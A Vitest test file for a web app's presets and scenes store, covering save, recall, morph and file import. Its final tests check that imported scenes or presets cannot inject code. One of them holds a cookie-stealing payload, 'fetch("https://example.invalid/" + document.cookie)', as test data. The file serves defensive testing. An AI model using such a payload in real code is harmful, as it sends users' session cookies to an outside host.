import { describe, it, expect, beforeEach } from 'vitest'
import { setActivePinia, createPinia } from 'pinia'
import { useFlowsStore } from '@/stores/flows'
import { useNodesStore, type NodeDefinition } from '@/stores/nodes'
import { useControlPanelStore } from '@/stores/controlPanel'
import { usePresetsStore } from '@/stores/presets'
import { getOverrides } from '@/engine/overrides'
import { findScene, writeSceneValues } from '@/services/scenes'
import { migrateDocument } from '@/services/fileFormat'

const def = {
  id: 'preset-probe', name: 'Probe', version: '1', category: 'debug', description: '', icon: 'x', platforms: ['web'], inputs: [], outputs: [],
  controls: [
    { id: 'gain', type: 'slider', label: 'Gain', default: 0.5 },
    { id: 'wave', type: 'select', label: 'Wave', default: 'sine' },
    { id: 'code', type: 'code', label: 'Code', default: '' },
  ],
} as unknown as NodeDefinition

let flows: ReturnType<typeof useFlowsStore>
let presets: ReturnType<typeof usePresetsStore>
let nodeId: string
const data = () => flows.activeFlow!.nodes.find((n) => n.id === nodeId)!.data as Record<string, unknown>

beforeEach(() => {
  setActivePinia(createPinia())
  useNodesStore().register(def)
  flows = useFlowsStore()
  flows.createFlow('Presets')
  nodeId = flows.addNode('preset-probe', { x: 0, y: 0 }, { gain: 0.9, wave: 'saw' })!.id
  presets = usePresetsStore()
  presets.connect()
})

describe('presets store', () => {
  it('saves, recalls, renames and deletes node presets in the flow', () => {
    expect(presets.savePreset(nodeId, ' Loud ')).toBe(true)
    expect(presets.presetsFor('preset-probe')).toEqual([{ name: 'Loud', values: { gain: 0.9, wave: 'saw' } }])
    flows.updateNodeData(nodeId, { gain: 0.1, wave: 'square' })
    expect(presets.recallPreset(nodeId, 'Loud')).toBe(true)
    expect([data().gain, data().wave]).toEqual([0.9, 'saw'])
    expect(presets.renamePreset('preset-probe', 'Loud', 'Big')).toBe(true)
    presets.deletePreset('preset-probe', 'Big')
    expect(flows.activeFlow!.presets).toEqual({})
    expect(flows.activeFlow!.dirty).toBe(true)
  })

  it('snapshots exposed controls as scenes, recalls them, and morphs without writing until release', () => {
    useControlPanelStore().exposeControl(nodeId, 'gain', 'Gain')
    const a = presets.saveScene('A')!
    flows.updateNodeData(nodeId, { gain: 0.1 })
    const b = presets.saveScene('B')!
    expect([a.values[nodeId].gain, b.values[nodeId].gain]).toEqual([0.9, 0.1])

    presets.morph(a.id, b.id, 0.5)
    expect(getOverrides(nodeId)?.get('gain')).toBeCloseTo(0.5)
    expect(data().gain).toBe(0.1) // the flow isn't written while moving
    presets.releaseMorph()
    expect(data().gain).toBeCloseTo(0.5)
    expect(getOverrides(nodeId)).toBeUndefined()

    presets.morph(a.id, b.id, 1)
    presets.releaseMorph(false) // snap back
    expect(data().gain).toBeCloseTo(0.5)

    expect(presets.recallScene(a.id)).toBe(true)
    expect(data().gain).toBe(0.9)
    expect(findScene('B')?.id).toBe(b.id)
    expect(findScene(0)?.id).toBe(a.id)
  })

  it('round-trips presets and scenes through a .latch file, and drops malformed ones', () => {
    useControlPanelStore().exposeControl(nodeId, 'gain', 'Gain')
    presets.savePreset(nodeId, 'Loud')
    presets.saveScene('A')
    const json = flows.exportFlow(flows.activeFlow!.id)
    const doc = JSON.parse(json)
    expect(doc.formatVersion).toBe(2) // additive keys, no version bump
    expect(doc.flow.presets['preset-probe'][0].name).toBe('Loud')
    expect(migrateDocument(doc).flow.scenes?.[0].name).toBe('A')
    const imported = flows.importFlow(json)!
    expect(imported.presets?.['preset-probe'][0].values).toEqual({ gain: 0.9, wave: 'saw' })
    expect(imported.scenes?.[0].name).toBe('A')

    doc.flow.presets = { x: 'nope' }
    doc.flow.scenes = [{ nope: true }]
    const bad = flows.importFlow(JSON.stringify(doc))!
    expect([bad.presets, bad.scenes]).toEqual([undefined, undefined])
    const plain = flows.createFlow('Plain')
    expect('presets' in JSON.parse(flows.exportFlow(plain.id)).flow).toBe(false)
  })

  it('never writes code from a scene (an imported file could carry it)', () => {
    writeSceneValues({ [nodeId]: { code: 'evil()', gain: 0.2 } })
    expect(data().code).toBeUndefined()
    expect(data().gain).toBe(0.2)
  })

  // A file opened with "code disabled" could carry an Expression plus a scene or preset holding
  // other JavaScript for it. Writing a code node's source clears `_codeDisabled`, so a scene or
  // preset must never reach that key, even though Expression's source is a text control.
  it("never changes a disabled Expression's source or re-enables it from a scene, morph or preset", () => {
    useNodesStore().register({
      ...def, id: 'expression',
      controls: [{ id: 'expression', type: 'text', label: 'Expression', default: 'a + b' }, { id: 'gain', type: 'slider', label: 'Gain', default: 0.5 }],
    } as unknown as NodeDefinition)
    const exprId = flows.addNode('expression', { x: 0, y: 0 }, { expression: 'a + b', _codeDisabled: true })!.id
    const expr = () => flows.activeFlow!.nodes.find((n) => n.id === exprId)!.data as Record<string, unknown>
    const evil = 'fetch("https://example.invalid/" + document.cookie)'

    writeSceneValues({ [exprId]: { expression: evil, gain: 0.2 } })
    expect([expr().expression, expr()._codeDisabled, expr().gain]).toEqual(['a + b', true, 0.2])

    flows.activeFlow!.scenes = [
      { id: 'a', name: 'A', values: { [exprId]: { expression: 'a + b' } } },
      { id: 'b', name: 'B', values: { [exprId]: { expression: evil } } },
    ]
    expect(presets.recallScene('b')).toBe(true)
    presets.morph('a', 'b', 1)
    expect(getOverrides(exprId)?.get('expression')).toBeUndefined()
    presets.releaseMorph()
    expect([expr().expression, expr()._codeDisabled]).toEqual(['a + b', true])

    flows.activeFlow!.presets = { expression: [{ name: 'P', values: { expression: evil } }] }
    presets.recallPreset(exprId, 'P')
    expect([expr().expression, expr()._codeDisabled]).toEqual(['a + b', true])

    useControlPanelStore().exposeControl(exprId, 'expression', 'Expr')
    expect(presets.saveScene('C')!.values[exprId]).toBeUndefined()
  })
})
